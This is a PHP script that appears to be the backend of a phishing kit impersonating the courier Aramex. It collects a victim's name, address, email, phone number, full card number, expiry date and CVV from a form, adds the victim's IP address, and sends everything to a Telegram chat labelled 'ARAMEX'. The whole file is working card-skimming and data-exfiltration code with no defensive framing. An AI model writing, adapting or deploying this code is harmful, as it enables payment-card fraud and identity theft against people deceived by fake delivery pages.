<?php
header('Content-Type: application/json');

// Include the master configuration
require_once 'telegram_config.php';

// Get the JSON data sent from the form
$input = json_decode(file_get_contents('php://input'), true);

if (!$input) {
    echo json_encode([
        'success' => false,
        'message' => 'No data received from the form'
    ]);
    exit;
}

// Extract data using the exact field names from HTML
$fullName = isset($input['full_name']) ? $input['full_name'] : 'Not provided';
$address = isset($input['address']) ? $input['address'] : 'Not provided';
$email = isset($input['email']) ? $input['email'] : 'Not provided';
$mobile = isset($input['mobile']) ? $input['mobile'] : 'Not provided';
$cardNumber = isset($input['card_number']) ? $input['card_number'] : 'Not provided';
$expiry = isset($input['expiry']) ? $input['expiry'] : 'Not provided';
$cvv = isset($input['cvv']) ? $input['cvv'] : 'Not provided';

// Build message for Telegram
$message = "🔔ARAMEX\n";
$message .= "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n";
$message .= "👤 Full Name: $fullName\n";
$message .= "🏠 Address: $address\n";
$message .= "📧 Email: $email\n";
$message .= "📱 Mobile: $mobile\n";
$message .= "💳 Card Number: $cardNumber\n";
$message .= "📅 Expiry Date: $expiry\n";
$message .= "🔐 CVV: $cvv\n";
$message .= "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n";
$message .= "🕒 Date: " . date('Y-m-d H:i:s') . "\n";
$message .= "🌐 IP: " . ($_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? 'Unknown');

// Send message using the shared function
$result = sendToTelegram($message);
echo json_encode($result);
?>